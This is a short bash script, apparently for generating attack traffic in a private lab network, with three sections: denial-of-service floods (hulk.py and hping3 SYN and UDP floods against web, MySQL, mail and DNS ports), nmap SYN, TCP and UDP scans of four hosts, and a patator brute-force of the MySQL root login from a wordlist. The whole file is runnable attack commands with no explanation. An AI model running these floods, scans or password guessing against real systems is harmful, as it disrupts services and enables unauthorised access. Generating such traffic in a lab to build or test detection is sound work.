#!/bin/bash

## DoS

python3 hulk.py
  # 192.168.0.2
  # 80

timeout 6 hping3 -S --flood -V 192.168.0.2 -p 80
timeout 6 hping3 -S --flood -V 192.168.0.3 -p 3306
timeout 6 hping3 -S --flood -V 192.168.0.4 -p 25
timeout 6 hping3 -S --flood -V 192.168.0.4 -p 143
timeout 6 hping3 --udp --flood -p 53 192.168.0.1


## Probe

nmap -sS -T4 -Pn 192.168.0.1
nmap -sS -T4 -Pn 192.168.0.2
nmap -sS -T4 -Pn 192.168.0.3
nmap -sS -T4 -Pn 192.168.0.4

nmap -sT -T4 -Pn 192.168.0.1
nmap -sT -T4 -Pn 192.168.0.2
nmap -sT -T4 -Pn 192.168.0.3
nmap -sT -T4 -Pn 192.168.0.4

nmap -sU -T4 -Pn --top-ports 50 192.168.0.1
nmap -sU -T4 -Pn --top-ports 50 192.168.0.2
nmap -sU -T4 -Pn --top-ports 50 192.168.0.3
nmap -sU -T4 -Pn --top-ports 50 192.168.0.4


## Brute Force

patator mysql_login user=root password=FILE0 0=/root/wordlist.txt host=192.168.0.3 -x ignore:fgrep='Access denied for user'
